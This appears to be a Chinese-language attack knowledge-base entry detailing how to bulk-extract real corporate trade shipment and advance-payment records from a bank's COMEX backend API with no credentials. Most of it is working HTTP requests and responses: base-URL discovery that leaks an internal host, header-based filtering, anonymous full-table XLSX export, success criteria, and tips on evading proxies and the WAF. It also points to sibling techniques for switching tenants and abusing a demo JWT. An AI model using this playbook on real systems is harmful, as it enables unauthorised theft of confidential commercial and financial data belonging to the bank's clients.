# OBE COMEX 预付款 BFF：零凭据匿名批量取件（/dispatches + /advance-payments + XLSX 导出）

目标形态：`https://<OBE_HOST>/obe/modulos/comercio-exterior/comex-pagos-anticipados/api/v1.0`

> 同族条目：kb 1070（operations / SWIFT pacs.008 / 清算单据 / advance-payments 导出，header 传参打法）、
> kb 1079（header `cuitEmpresaSeleccionada` 切换企业租户）、kb 1074（公开演示 JWT + permissions 放行）。
> 本条负责 **业务单据本体面**：`/dispatches`（发运/正式化申报）与 `/advance-payments`（预付款），
> 以及三条可复用结论：① 过滤参数走请求头；② 两个 `/export-to-excel` 匿名全量导出；
> ③ 分页键全部被服务端忽略（该面不存在服务端分页，但批量性由导出承担）。

## 1. 前置条件

1. OBE 企业端公网可达，`/obe/` 路径存在。
2. **零账号、零 Cookie、零 Authorization，甚至不需要任何自定义头**（X-Canal / X-Usuario / X-Aplicacion 都非必需）。
3. 网络直连：`curl --noproxy '*'` 或 `requests.Session().trust_env=False`。
   挂代理会拿到代理页，造出假 200 / 假 404 —— 本类目标第一误判源。
4. 限速 ≥2.5~3s/请求，全程只 GET，不触碰任何写端点。

## 2. 拿真实 BFF 基址（先做，避免猜路径导致软 404）

```http
GET /obe/modulos/comercio-exterior/assets/settings.json HTTP/1.1
Host: <OBE_HOST>

HTTP/1.1 200 application/json
{
  "bffBaseUrl": "https://<OBE_HOST>/obe/modulos/comercio-exterior/comex-pagos-anticipados/api/",
  "eComexWeb": "http://<INTERNAL_HOST>:9083"
}
```

- `bffBaseUrl` 是权威前缀；SPA 的 `assets` 与 `api` 目录名不同，不读它容易猜错（如漏掉 `comex-pagos-anticipados/api/v1.0`）而误判 404。
- `eComexWeb` 回吐内网主机名 + 端口（遗留 COMEX 老系统），可作内网测绘线索。

## 3. 一击定性：发运/正式化申报单据

```http
GET /obe/modulos/comercio-exterior/comex-pagos-anticipados/api/v1.0/dispatches HTTP/1.1
Host: <OBE_HOST>
Accept: application/json
（无 Cookie、无 Authorization、无 X-Canal/X-Usuario/X-Aplicacion）

HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 13515

[{
  "Destinacion": "<DESTINATION_CODE>",
  "FechaOficializacion": "15/10/2025",
  "Vendedor": "<SUPPLIER_REDACTED>",
  "Estado": "Vigente",
  "ImporteFOB": "<AMOUNT>",
  "ImporteFLETE": "<AMOUNT>",
  "ImporteSEGURO": "<AMOUNT>"
}, … 共 22 条]
```

泄露内容：真实企业外贸发运 / 正式化申报单据，含境外供应商名称、Destinacion 编号、正式化日期、状态，
以及 FOB 金额、运费、保险金额拆分 —— 可直接还原企业的进口流向、贸易对手与单笔货值。

## 4. ★过滤参数走请求头，不走 query★（本条最实用的增量）

前端把业务参数 `append` 进 `HttpHeaders` 再请求，所以 `?state=V` 之类 query **不生效**。
同名请求头才是有效通道，服务端真的按它过滤（实测可枚举全集且正交、无隐藏分页）：

| 头名 | 取值 | 实测效果 |
|---|---|---|
| `state` | `V` = Vigente / `T` = Terminado | V → 21 条；T → 1 条；21+1=22=全集 |
| `officialization-date-from` | `yyyy-MM-dd` | 2026-03-01 → 与下一项合用得 2 条 |
| `officialization-date-until` | `yyyy-MM-dd` | 2026-03-31（命中两条：27/03、31/03） |
| `type` | `N` / `C` / `R` | N → 19 条 |

日期格式错误会 **400 并点名业务控制器**（这本身是穿透鉴权的证据，不要误判为拦截）：

```http
GET .../api/v1.0/dispatches
officialization-date-from: 01/03/2026
officialization-date-until: 31/03/2026

HTTP/1.1 400  381 B
{"errores":[{"detalle":"The value '31/03/2026' is not valid.",
             "origen":"BFF.Obe.Comercio.Exterior.Controllers.V1.PaymentController.GetDispatches"}]}
```

## 5. ★批量取件主力：/export-to-excel 匿名返回整份 OOXML 业务表★

一次请求即拿到全量表格，比逐条取 JSON 更"像报表"，也更适合证明批量性：

```http
GET .../api/v1.0/dispatches/export-to-excel HTTP/1.1
Host: <OBE_HOST>

HTTP/1.1 200 OK
Content-Type: application/vnd.ms-excel
Content-Length: 23214
Content-Disposition: attachment; filename=dispatches.xls
```

- 载荷实为 **OOXML (XLSX)**（扩展名/Content-Type 是 `.xls` 的旧写法，用 openpyxl 可直接打开）。
- 表头区第 8–10 行给出汇总：`Estado | Registros | 22 / Vigentes | 21 / Terminados | 1`，随后 22 条数据行。
- 同一份导出**同样受第 4 节过滤头影响**：带 2026-03 窗口 → 20952B，`Registros 2`。
  即"按状态/日期/类型导出任意子集"是可行的。

预付款面同形：

```http
GET .../api/v1.0/advance-payments/export-to-excel HTTP/1.1
Host: <OBE_HOST>

HTTP/1.1 200 OK
Content-Length: 20462
Content-Disposition: attachment; filename=pagos-anticipados.xls
# 表头 Registros 1
```

## 6. 预付款单据 JSON 面

```http
GET .../api/v1.0/advance-payments HTTP/1.1
Host: <OBE_HOST>
Accept: application/json

HTTP/1.1 200 OK / 407 B

[{
  "ReferenciaMSD": "<MSD_REF>",
  "FechaPago": "19/03/2026",
  "ReferenciaOperacion": "<OP_REF>",
  "CodigoConceptoBCRA": "B10",
  "NroBoleto": "<NUMBER>",
  "SiglaDivisa": "USD",
  "Importe": "<AMOUNT>",
  "Estado": "Vigente",
  "Saldo": "<AMOUNT>",
  "NombreBeneficiario": "<BENEFICIARY_REDACTED>"
}]
```

字段语义：MSD 参考号、付款日期、操作参考号、BCRA 概念码（B10 等）、提单号、币种、金额、状态、余额、受益人名称。

> 注：预付款条数是该匿名主体下的快照，不同时间点会变化（本次 1 条；同族另一时段观测到 38 条）。
> 判据不要写死条数，写"非空 + 字段结构匹配 + 受益人各异"。

## 7. 负控 ①：分页键被服务端完全忽略（省时间的证否）

| 变体（query 与 header 两种形态） | 结果 |
|---|---|
| 裸 GET `/dispatches` | 200 / 13515 B / sha256 前 16 = `aa3e7ffba01254ad` / 22 条 |
| `?page=2&offset=10&limit=10` | 200 / 13515 B / **同 sha** |
| `?pageSize=10` / `?maxResults=10` / `?firstResult=10` | 同上 |
| 请求头 `page: 2` / `offset: 10` / `limit: 10` | 同上 |
| `?limit=1000` | 同上 |

结论：**本面不存在服务端分页**（前端 `resultsPerPage=10` 是客户端切片）。
批量性不靠翻页，靠第 5 节的整表导出 —— 不要再花时间枚举分页参数。

## 8. 负控 ②：主体是服务端固定的，不可按调用者切换

| 变体 | 结果 |
|---|---|
| 裸 GET（零头零凭据） | 200 / 13515 B / sha `aa3e7ffba01254ad…` |
| `X-Canal: COMEX` + `X-Usuario: <随机值>` + `X-Aplicacion: COMEX` | 200 / 13515 B / **同一 sha** |
| `?cuit=<真实企业 CUIT>` | 200 / 13515 B / **同一 sha** |
| 随机路径 `/api/v1.0/zzq60204nope` | **404 / 0 B**（排除 SPA catch-all，证明 200 是真端点） |

结论：响应逐字节相同 → 数据由服务端**固定的匿名企业上下文**取数，不随调用者/入参变化。
因此本面不能靠换身份枚举其他企业；但也意味着任何匿名访问者都能稳定拿到同一批真实单据。

> 注意区分：**query 的 `cuit=` 不生效**；切租户要用 header `cuitEmpresaSeleccionada`（kb 1079）。
> 两者不可混为一谈，否则会误判"已修复 / 无可切换主体"。

## 9. 稳定性观测

- `dispatches` 重复请求逐字节同 sha。
- 导出重复请求长度相同（23214 B），sha 不同 —— 仅 OOXML `docProps` 时间戳差异，行集/语义一致。
  判据用"长度 + 表头 Registros + 数据行数"，不要用导出文件的 sha。

## 10. 成立判据（满足前 2 条即成立）

1. `GET .../dispatches` 零 Cookie/零 Authorization/零自定义头 → 200、>10KB、条数两位数，
   字段含 `Destinacion / FechaOficializacion / Vendedor / ImporteFOB / ImporteFLETE / ImporteSEGURO / Estado`；
2. `GET .../dispatches/export-to-excel` 无凭据 → 200、`attachment; filename=dispatches.xls`、OOXML 可被 openpyxl 打开，
   表头 `Registros N` 与数据行数一致；
3. `GET .../advance-payments` 与 `.../advance-payments/export-to-excel` 同上 → 非空且字段结构匹配；
4. `state: V` 与 `state: T` 条数之和等于无参条数（证明过滤真实生效且无隐藏分页）；
5. 随机路径 404/0B（排除 catch-all）。

## 11. 失败时的常见原因

- **走代理**：缺 `--noproxy '*'` → 代理页假 200/假 404，正负控全失真，最常见误判。
- **路径不完整**：漏 `comex-pagos-anticipados/api/v1.0`，或把 `api/v1.0` 写成 `api` → 404。
  正确前缀先从同模块 `assets/settings.json` 的 `bffBaseUrl` 取。
- **过滤参数写成 query**：`?state=V` 不生效，必须用同名请求头（第 4 节）。
- **日期格式**：必须 `yyyy-MM-dd`，`dd/MM/yyyy` 回 400——这是业务校验，不是鉴权拦截。
- **把 400 当鉴权拦截**：本 BFF 的 400 由业务控制器抛出（`origen` 直接给出 `PaymentController.*`），属穿透证据。
- **指望翻页拿全量**：分页键全被忽略，直接用 `/export-to-excel`。
- **以为 `?cuit=` 能切企业**：单据面不认 query 的 cuit，见第 8 节。
- **请求过密**：触发 WAF/限速，保持 ≥2.5–3s。

## 12. 影响与边界

- 影响：匿名读取企业外贸业务单据本体（发运/正式化申报 22 条 + 预付款 1 条），
  并可**一键导出整份 XLSX**（含对手方名称、FOB/运费/保险金额、状态、日期），
  结合 header 过滤可按状态/日期/类型定向取子集 —— 属可重复的批量取件路径，商业机密 + 金融数据双重泄露，high。
- 边界：全程只读 GET，未做任何写操作，未证明可发起/修改支付；
  单据条数是该匿名上下文下的固定快照，不代表全库；主体不可切换。
- 降级条件：零凭据返回 401/403；或随机路径也返回相同大小 200（catch-all）；
  或补过滤头后 `origen` 不再是业务控制器。